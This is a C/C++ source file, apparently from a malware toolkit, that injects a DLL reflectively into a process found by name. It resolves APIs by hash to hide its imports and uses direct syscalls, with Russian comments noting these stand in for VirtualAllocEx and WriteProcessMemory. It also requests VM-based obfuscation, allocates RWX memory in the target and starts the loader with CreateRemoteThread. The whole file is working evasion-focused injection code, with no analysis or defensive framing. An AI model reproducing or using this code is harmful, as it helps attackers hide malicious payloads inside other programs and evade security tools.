#include <windows.h>
#include <stdint.h>
#include <time.h>
#include <TlHelp32.h>

#include "execute/injector.h"
#include "Utils/obfuscate.h"
#include "api_resolver/resolver.h"
#include "Utils/json.h"
#include "crt/Mystring.h"
#include "sys/Syscalls.h"
#include "network/network.h"
#include "crypto/crypto.h"
#include "parser/dll_parser.h"

#define H_REFLECTIVELOADER 0x78147205

typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot)(DWORD dwFlags, DWORD th32ProcessID);
typedef BOOL (WINAPI *pProcess32FirstW)(HANDLE hSnapshot, LPPROCESSENTRY32W lppe);
typedef BOOL (WINAPI *pProcess32NextW)(HANDLE hSnapshot, LPPROCESSENTRY32W lppe);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE hObject);
typedef DWORD (WINAPI *pWaitForSingleObject)(HANDLE hHandle, DWORD dwMilliseconds);

static bool wstr_ieq(const wchar_t* s1, const wchar_t* s2) {
    while (*s1 && *s2) {
        wchar_t c1 = (*s1 >= L'A' && *s1 <= L'Z') ? *s1 + 32 : *s1;
        wchar_t c2 = (*s2 >= L'A' && *s2 <= L'Z') ? *s2 + 32 : *s2;
        if (c1 != c2) return false;
        s1++; s2++;
    }
    return *s1 == *s2;
}

DWORD GetPidByName(const wchar_t* name) {
    DWORD pid = 0;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return 0;

    pCreateToolhelp32Snapshot MyCreateToolhelp32Snapshot = 
        (pCreateToolhelp32Snapshot)GetExportByHash(k32, H_CREATETOOLHELP32SNAPSHOT);
    pProcess32FirstW MyProcess32FirstW = 
        (pProcess32FirstW)GetExportByHash(k32, H_PROCESS32FIRSTW);
    pProcess32NextW MyProcess32NextW = 
        (pProcess32NextW)GetExportByHash(k32, H_PROCESS32NEXTW);
    pCloseHandle MyCloseHandle = 
        (pCloseHandle)GetExportByHash(k32, H_CLOSEHANDLE);

    if (!MyCreateToolhelp32Snapshot || !MyProcess32FirstW || !MyProcess32NextW || !MyCloseHandle) {
        return 0;
    }

    HANDLE hSnap = MyCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);

    if (MyProcess32FirstW(hSnap, &pe)) {
        do {
            if (wstr_ieq(pe.szExeFile, name)) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (MyProcess32NextW(hSnap, &pe));
    }

    MyCloseHandle(hSnap);
    return pid;
}
__attribute__((annotate("obf: vm(hardened=1,useAES=1,regEncrypt=1)")))
HMODULE LoadLibraryR(Vector<BYTE>& dllBuffer, DWORD targetPid, DWORD* outExitCode) {
    if (!EnsureSyscallTable()) {
        return nullptr;
    }
    if (outExitCode) *outExitCode = 0;

    if (dllBuffer.empty()) {
        return nullptr;
    }

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) {
        return nullptr;
    }

    pOpenProcess MyOpenProcess = (pOpenProcess)GetExportByHash(k32, H_OPENPROCESS);
    pCloseHandle MyCloseHandle = (pCloseHandle)GetExportByHash(k32, H_CLOSEHANDLE);
    pWaitForSingleObject MyWaitForSingleObject = (pWaitForSingleObject)GetExportByHash(k32, H_WAITFORSINGLEOBJECT);

    if (!MyOpenProcess || !MyCloseHandle || !MyWaitForSingleObject) {
        return nullptr;
    }

    HANDLE hProcess = MyOpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
        PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, targetPid);
    if (!hProcess) {
        return nullptr;
    }

    DWORD reflectiveOffset = FindExportRVA_ByHash(dllBuffer, H_REFLECTIVELOADER);
    if (reflectiveOffset == 0) {
        MyCloseHandle(hProcess);
        return nullptr;
    }

    // --- NtAllocateVirtualMemory (вместо VirtualAllocEx) ---
    PVOID pRemote = NULL;
    SIZE_T regionSize = dllBuffer.size();
    NTSTATUS st = s_NtAllocateVirtualMemory(
        hProcess, &pRemote, 0, &regionSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (st != 0 || !pRemote) {
        MyCloseHandle(hProcess);
        return nullptr;
    }

    // --- NtWriteVirtualMemory (вместо WriteProcessMemory) ---
    SIZE_T bytesWritten = 0;
    st = s_NtWriteVirtualMemory(
        hProcess, pRemote, (PVOID)&dllBuffer[0],
        dllBuffer.size(), &bytesWritten);
    if (st != 0) {
        MyCloseHandle(hProcess);
        return nullptr;
    }

    PVOID pReflectiveLoader = (BYTE*)pRemote + reflectiveOffset;

    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pReflectiveLoader, NULL, 0, NULL);
    if (!hThread) {
        MyCloseHandle(hProcess);
        return nullptr;
    }

    if (MyWaitForSingleObject) {
        MyWaitForSingleObject(hThread, INFINITE);
    }

    DWORD exitCode = 0;
    typedef BOOL (WINAPI *pGetExitCodeThread)(HANDLE, LPDWORD);
    pGetExitCodeThread MyGetExitCodeThread =
        (pGetExitCodeThread)GetExportByHash(k32, H_GETEXITCODETHREAD);

    HMODULE hModule = nullptr;
    if (MyGetExitCodeThread && MyGetExitCodeThread(hThread, &exitCode)) {
        if (exitCode != 0 && exitCode != 0xC0000409 && exitCode != 0xC0000005) {
            hModule = (HMODULE)(ULONG_PTR)exitCode;
        }
        if (outExitCode) *outExitCode = exitCode;
    }

    if (MyCloseHandle) {
        MyCloseHandle(hThread);
        MyCloseHandle(hProcess);
    }

    return hModule;
}